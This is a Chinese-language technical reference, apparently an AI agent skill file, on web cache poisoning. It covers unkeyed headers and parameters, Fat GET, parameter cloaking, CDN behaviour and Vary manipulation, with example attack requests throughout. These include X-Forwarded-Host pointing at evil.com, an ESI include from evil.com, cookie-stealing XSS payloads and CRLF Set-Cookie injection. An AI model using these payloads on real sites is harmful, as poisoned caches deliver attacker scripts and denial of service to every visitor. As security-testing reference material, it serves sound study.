# Web 缓存投毒技术 — 高级参考

> **AI LOAD INSTRUCTION**：当你需要明确区分缓存投毒与缓存欺骗，或需要未键控头部/参数投毒技术、Fat GET 缓存投毒、参数隐藏、CDN 特定行为或 Vary 头部攻击时加载本文档。假定缓存欺骗基础内容的主文档 [SKILL.md](./SKILL.md) 已经加载。

---

## 1. WEB 缓存投毒 vs WEB 缓存欺骗

这些是 **不同的攻击类别** — 不要混淆。

| 方面 | 缓存投毒 | 缓存欺骗 |
|---|---|---|
| **目标** | 向所有用户提供 **恶意内容** | 窃取 **受害者的认证数据** |
| **触发者** | 攻击者发送投毒请求 | 受害者访问构造的 URL |
| **被缓存的内容** | 攻击者控制的响应（XSS、重定向） | 受害者的认证响应 |
| **受害者** | 所有命中缓存的用户 | 数据被缓存的那位特定受害者 |
| **攻击者角色** | 主动（发送带未键控投毒的请求） | 被动（等待受害者，然后读取缓存） |
| **关键技术** | 未键控输入操纵 | 路径混淆 / 追加扩展名 |
| **检测信号** | 响应包含意外的注入内容 | 无需认证即可访问认证内容 |

### 攻击流程对比

```
CACHE POISONING:
  Attacker → sends request with X-Forwarded-Host: evil.com
  → Cache stores response with evil.com references
  → Normal users get poisoned response

CACHE DECEPTION:
  Attacker → tricks victim into visiting /profile/x.css
  → Server returns victim's profile data (ignores x.css)
  → Cache stores response (thinks it's static CSS)
  → Attacker fetches /profile/x.css → reads victim's data
```

---

## 2. 未键控头部投毒

### 2.1 缓存键基础

**缓存键** 是缓存用来判断已存储响应是否匹配某个请求的依据。通常包括：
- HTTP 方法
- Host 头部
- URL 路径
- 查询字符串（有时）

**通常不包含**（= 未键控）：
- 大多数请求头部
- Cookie（有时）
- 请求 body（对于 GET）

如果未键控输入在响应中被 **回显**，它就可以被投毒。

### 2.2 X-Forwarded-Host 投毒

最常见的缓存投毒向量。

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

HTTP/1.1 200 OK
...
<script src="https://evil.com/static/app.js"></script>
```

如果 `X-Forwarded-Host` 不在缓存键中，却在响应中被回显 → 投毒会存储 `evil.com` 的 JavaScript，影响所有请求 `/` 的用户。

**常见回显点**：
- `<script src="...">` 与 `<link href="...">`
- Open Graph meta 标签：`<meta property="og:url" content="...">`
- Canonical 链接：`<link rel="canonical" href="...">`
- 资源预取：`<link rel="dns-prefetch" href="...">`
- 动态 import map

### 2.3 X-Forwarded-Scheme / X-Forwarded-Proto

在缓存响应中强制 HTTPS → HTTP 降级：

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Scheme: http

HTTP/1.1 301 Moved
Location: http://target.com/    ← now HTTP, not HTTPS
```

缓存会存储一个指向 HTTP 的重定向 → 对所有被缓存用户构成 MITM 机会。

### 2.4 X-Original-URL / X-Rewrite-URL

某些框架（IIS/ASP.NET、Symfony）使用这些头部覆盖请求路径：

```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /admin/delete-user?id=1

Cache key = GET /
But server processes /admin/delete-user?id=1
Response gets cached under /
```

### 2.5 多个 Host 头部

```http
GET / HTTP/1.1
Host: target.com
Host: evil.com

# Some caches key on first Host, some apps use last Host
# If cache keys on target.com but app reflects evil.com → poisoned
```

### 2.6 X-Forwarded-Port

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Port: 1337

# If port is reflected in absolute URLs:
# <a href="https://target.com:1337/path">
# May cause resource loading failures → DoS via cache poisoning
```

### 2.7 发现方法论

```bash
# Step 1: Identify cache (check response headers)
curl -v https://target.com/ 2>&1 | grep -i "x-cache\|age\|via\|cf-cache"

# Step 2: Find reflected unkeyed headers
# Send request with unique header values:
curl -H "X-Forwarded-Host: canary123.com" https://target.com/ | grep "canary123"
curl -H "X-Forwarded-Scheme: canary" https://target.com/ | grep "canary"
curl -H "X-Original-URL: /canary" https://target.com/ | grep "canary"

# Step 3: Verify it's unkeyed
# Send normal request → check if canary value is in cached response:
curl https://target.com/ | grep "canary123"
# If found → successfully poisoned

# Tool: Param Miner (Burp extension) automates unkeyed header discovery
```

---

## 3. 未键控参数投毒

### 3.1 概念

某些查询参数被排除在缓存键之外（用于跟踪、分析等），但会在响应中被回显。

### 3.2 常见未键控参数

```
utm_content      utm_source       utm_medium       utm_campaign
utm_term         fbclid           gclid            _ga
dclid            msclkid          mc_eid           ref
callback         jsonp            _                cb
```

### 3.3 攻击示例

```http
GET /page?utm_content="><script>alert(1)</script> HTTP/1.1
Host: target.com

HTTP/1.1 200 OK
...
<a href="/page?utm_content="><script>alert(1)</script>">Share</a>
```

缓存键：`GET /page`（utm_content 被排除）
响应：包含 XSS payload
结果：所有访问 `/page` 的用户都会受到 XSS。

### 3.4 参数发现

```bash
# Burp Param Miner: "Guess query parameters" scan

# Manual: append unique parameter and check if cache key changes
curl "https://target.com/page?cachebuster=abc123" -v
# → X-Cache: MISS (new cache entry? or same as /page?)

curl "https://target.com/page" -v
# → X-Cache: HIT and response matches previous? Then /page is the key (query excluded)
# → X-Cache: MISS? Then query IS in the key
```

### 3.5 JavaScript 中的回显参数

```http
GET /page?callback=alert HTTP/1.1

HTTP/1.1 200 OK
<script>
var config = {
  callback: "alert",  // reflected from query parameter
  ...
};
</script>
```

如果 `callback` 被排除在缓存键之外，但在 JavaScript 中被回显：

```http
GET /page?callback=alert(document.cookie)// HTTP/1.1
```

所有请求 `/page` 的用户都会得到缓存结果。

---

## 4. FAT GET 缓存投毒

### 4.1 概念

某些源站接受并处理 GET 请求的 **body**（尽管 RFC 不鼓励这样做）。如果缓存忽略 body（不在缓存键中），而源站会回显 body 内容，响应就可能被投毒。

### 4.2 示例

```http
GET /api/config HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

callback=alert(1)

HTTP/1.1 200 OK
Content-Type: application/javascript
Cache-Control: public, max-age=3600

alert(1)({"theme":"default","lang":"en"})
```

缓存键：`GET /api/config`（body 未包含）
响应：包含攻击者的 callback 值
结果：所有用户都会得到 `alert(1)`，即加载 `/api/config` 时的响应。

### 4.3 检测

```bash
# Step 1: Check if origin processes GET body
curl -X GET https://target.com/api/endpoint \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "param=canary_value"
# Check if canary_value appears in response

# Step 2: Check if response is cached
curl https://target.com/api/endpoint
# Check X-Cache header and whether canary_value persists

# If canary in cached response → Fat GET poisoning confirmed
```

### 4.4 会处理 GET body 的框架

| 框架 | GET body 处理 |
|---|---|
| Ruby on Rails | 是（默认解析） |
| Express.js | 取决于中间件（body-parser） |
| Django | 是（带 body 的 GET 会填充 request.POST） |
| Flask | 是（request.form 可用） |
| ASP.NET | 取决于模型绑定配置 |
| Spring | 取决于 `@RequestBody` 注解 |

---

## 5. 参数隐藏

### 5.1 分号作为参数分隔符

某些平台将 `;` 视为参数分隔符，另一些则不会：

```http
GET /page?legit=value;poison=xss HTTP/1.1

# Ruby on Rails: parses as two params: legit=value, poison=xss
# PHP: parses as one param: legit=value;poison=xss
# Cache (Varnish): may key on "legit=value;poison=xss" as opaque string
```

**利用**：如果缓存以完整查询字符串为键，但后端将 `;` 解析为分隔符：

```http
GET /page?legit=value;callback=alert(1) HTTP/1.1

# Cache key: /page?legit=value;callback=alert(1)
# Origin parses: legit=value AND callback=alert(1)
# Response reflects: alert(1) in callback
# Next request to /page?legit=value;callback=alert(1) gets poisoned response
```

### 5.2 不同分隔符解析

| 平台 | `;` 行为 | `&` 行为 |
|---|---|---|
| PHP | 字面量（值的一部分） | 参数分隔符 |
| Ruby on Rails | 参数分隔符 | 参数分隔符 |
| Java (Servlet) | 参数分隔符（路径中的 `;` = path parameter） | 参数分隔符 |
| ASP.NET | 取决于配置 | 参数分隔符 |
| Node.js (querystring) | 字面量 | 参数分隔符 |
| Python (urllib) | 可配置为分隔符 | 参数分隔符 |

### 5.3 重复参数

```http
GET /page?param=safe&param=<script>alert(1)</script> HTTP/1.1

# Cache may key on first occurrence: param=safe
# Origin may use last occurrence: param=<script>alert(1)</script>
```

| 平台 | 重复参数行为 |
|---|---|
| PHP | 取最后一个值 |
| ASP.NET | 逗号连接（两个值都保留） |
| Ruby on Rails | 取最后一个值 |
| Python Flask | 取第一个值 |
| Java Servlet | `getParameter` 取第一个值，`getParameterValues` 取所有值 |
| Node.js Express | 包含所有值的数组 |

### 5.4 URL 路径参数隐藏

```http
# Semicolons in URL path (Java servlet path parameters):
GET /page;jsessionid=abc;param=value HTTP/1.1

# Tomcat/Jetty: strips ;param=value from path
# Cache: may include full path in key or strip differently
```

---

## 6. CDN 特定行为

### 6.1 Cloudflare

```
# Cache status header: cf-cache-status
# Values: HIT, MISS, EXPIRED, DYNAMIC, BYPASS

# Default caching: by file extension (.js, .css, .png, etc.)
# Query strings: included in cache key by default
# Headers in key: Host only

# Page Rules: can force cache of HTML / API responses
# Cache-Control respected: yes

# Bypass methods:
# - Set Cache-Control: no-cache on origin
# - Use __cf_chl_jschl_tk__ (Cloudflare challenge token) — not in key

# Interesting behaviors:
# - Cloudflare Workers can modify cache key
# - cf-connecting-ip header added (unkeyed, may be reflected)
# - True-Client-IP header (unkeyed on some plans)
```

### 6.2 AWS CloudFront

```
# Cache status header: x-cache (Hit from cloudfront / Miss from cloudfront)
# Also: x-amz-cf-id, x-amz-cf-pop

# Default cache key: Host + URI path + query string
# Query strings: can be configured (all, none, whitelist)
# Headers in key: configurable via Cache Policy (Host, Accept, etc.)
# Cookies in key: configurable (all, none, whitelist)

# Gotchas:
# - Default: query strings NOT in cache key (must configure)
# - Default: cookies NOT in cache key
# - Can whitelist specific headers/cookies into key

# Poisoning opportunity:
# If query strings excluded → append reflected param → poison
# If X-Forwarded-Host not in key but reflected → classic poisoning
```

### 6.3 Akamai

```
# Cache status header: X-Cache (TCP_HIT, TCP_MISS)
# Also: X-Akamai-Request-ID

# Cache key (default): Host + path + query (configurable)
# "Cache ID Modification" feature: custom key composition
# "Remove Vary Header" feature: strips Vary

# Interesting behaviors:
# - Pragma: akamai-x-cache-on (enable cache debug)
# - Pragma: akamai-x-get-cache-key (reveal cache key)
# - Akamai-Transform header (can affect response)
# - True-Client-IP (unkeyed, may be reflected)

# Revealing cache key (if debug enabled):
curl -H "Pragma: akamai-x-get-cache-key" https://target.com/ -v
```

### 6.4 Varnish

```
# Cache status header: X-Varnish (two IDs = HIT, one ID = MISS)
# Also: Age, Via (varnish)

# Default cache key: req.url (path + query)
# VCL customization: hash_data() in vcl_hash
# Default: does NOT cache requests with Cookie header

# Interesting behaviors:
# - obj.hits indicates number of cache hits
# - X-Varnish-Cache header (custom)
# - Builtin: strips If-Modified-Since on cache hit

# VCL key inspection:
# If you have access to VCL config, look at vcl_hash for key composition
# sub vcl_hash {
#   hash_data(req.url);
#   hash_data(req.http.host);
# }
```

### 6.5 Fastly

```
# Cache status header: X-Cache (HIT, MISS)
# Also: X-Served-By, X-Cache-Hits, X-Timer

# Fastly uses Varnish under the hood
# VCL-based configuration
# Default cache key: URL + Host
# Surrogate-Control header: overrides Cache-Control for CDN
# Fastly-Debug: 1 (if enabled → reveals cache details)

# Interesting behaviors:
# - Surrogate-Key header for purge targeting
# - stale-while-revalidate support
# - ESI (Edge Side Includes) support — can be attack vector
```

### 6.6 CDN 缓存键对比

| CDN | 默认缓存键组件 | 查询字符串默认 | Cookie 默认 |
|---|---|---|---|
| Cloudflare | Host + path + query | 包含 | 排除 |
| CloudFront | Host + path（query 可配置） | 默认排除 | 排除 |
| Akamai | Host + path + query | 包含 | 排除 |
| Varnish | URL（path + query） | 包含 | 排除（带 Cookie 不缓存） |
| Fastly | Host + URL | 包含 | 排除 |
| Nginx (proxy_cache) | `$scheme$proxy_host$request_uri` | 包含 | 排除 |

---

## 7. VARY 头部操纵

### 7.1 Vary 如何工作

`Vary` 头部告诉缓存哪些请求头部会影响响应。缓存必须为 Vary 头部的不同取值存储独立条目。

```http
HTTP/1.1 200 OK
Vary: Accept-Encoding, Accept-Language
```

这意味着：缓存必须以 `Accept-Encoding` 和 `Accept-Language` 的取值为键。

### 7.2 缓存分区攻击

如果 `Vary` 未包含应用用于生成不同内容的某个头部：

```http
# Application returns different content based on User-Agent:
GET / HTTP/1.1
User-Agent: Mozilla/5.0 (mobile)
→ Returns mobile version

GET / HTTP/1.1  
User-Agent: Mozilla/5.0 (desktop)
→ Returns desktop version

# If Vary does NOT include User-Agent:
# Cache stores one response for all User-Agent values
# Attacker can poison mobile users with desktop content (or vice versa)
```

### 7.3 Vary 头部注入

如果攻击者能影响 Vary 头部的值：

```http
# Application sets Vary based on request:
Vary: Accept-Encoding, X-Custom-Header

# If attacker adds X-Custom-Header:
GET / HTTP/1.1
X-Custom-Header: unique-value

# Cache creates new partition for this unique value
# Attacker poisons only this partition
# Then links victim to URL with same X-Custom-Header value
```

### 7.4 Vary: *（通配符）

```http
Vary: *
```

告诉缓存永远不要提供缓存版本。有些缓存遵守这一点，另一些则忽略。

| CDN | Vary: * 行为 |
|---|---|
| Cloudflare | 不缓存 |
| CloudFront | 不缓存 |
| Varnish | 取决于 VCL 配置 |
| Nginx | 不缓存（默认） |

### 7.5 Vary 缺失作为漏洞

```
# Application returns personalized content:
GET /dashboard HTTP/1.1
Cookie: session=USER_A_TOKEN
→ Returns User A's dashboard

# If response lacks Vary: Cookie AND cache stores it:
# → User B requests /dashboard → gets User A's cached dashboard
# This IS cache deception (without the victim needing to visit a crafted URL)
```

---

## 8. 高级技术

### 8.1 通过错误页面进行缓存投毒

```http
# Trigger a 404 with injected content:
GET /nonexistent%0D%0AX-Injected:%20yes HTTP/1.1
Host: target.com

# If 404 page reflects the requested path and is cached:
# All users requesting this path get the injected error page
```

### 8.2 Edge Side Includes (ESI) 注入

```http
# If CDN supports ESI and reflects unkeyed input:
GET / HTTP/1.1
X-Forwarded-Host: evil.com

Response:
<esi:include src="http://evil.com/xss.html"/>

# ESI is processed by the cache/CDN → fetches and includes evil content
```

### 8.3 通过响应头注入进行投毒

```http
# If unkeyed header is reflected in response headers:
GET / HTTP/1.1
X-Custom: value\r\nSet-Cookie: admin=true

# Response:
X-Custom: value
Set-Cookie: admin=true

# Cached → all users get the injected Set-Cookie
```

### 8.4 Web 缓存投毒 DoS

```http
# Poison response to return 403/500/redirect:
GET / HTTP/1.1
X-Forwarded-Host: thisdoesnotexist.com

# If origin tries to load resources from thisdoesnotexist.com:
# Response has broken resources → cached → DoS for all users
```

### 8.5 串联缓存投毒 + XSS

```http
# Step 1: Find unkeyed header reflected in HTML
GET /page HTTP/1.1
X-Forwarded-Host: "><script>alert(document.cookie)</script>.com

# Step 2: Response (if reflected unsanitized):
<link rel="canonical" href="https://"><script>alert(document.cookie)</script>.com/page">

# Step 3: Cache stores this response
# Step 4: All users visiting /page execute attacker's JavaScript
```

---

## 9. 测试检查清单

```
□ Identify cache layer and CDN product
  - Check: X-Cache, cf-cache-status, Age, Via, X-Varnish, X-Served-By
□ Determine cache key composition
  - Test: adding query params, headers, cookies — does cache key change?
□ Discover unkeyed inputs
  - Headers: X-Forwarded-Host, X-Forwarded-Scheme, X-Original-URL, True-Client-IP
  - Parameters: utm_*, fbclid, gclid, callback, jsonp
  - Body: GET request with body parameters
□ Check reflection of unkeyed inputs
  - In HTML body, JavaScript, response headers, redirect Location
□ Verify caching of poisoned response
  - X-Cache: HIT on follow-up clean request
  - Response still contains poison → confirmed
□ Test parameter cloaking
  - Semicolon separator differences
  - Duplicate parameter handling
□ Check Vary header
  - Missing Vary: Cookie on personalized content?
  - Can influence Vary header value?
□ CDN-specific tests
  - ESI support?
  - Debug headers enabled?
  - Cache key reveal features?
□ Impact assessment
  - Stored XSS via cache poisoning?
  - Account takeover via session fixation?
  - DoS via broken resources?
```
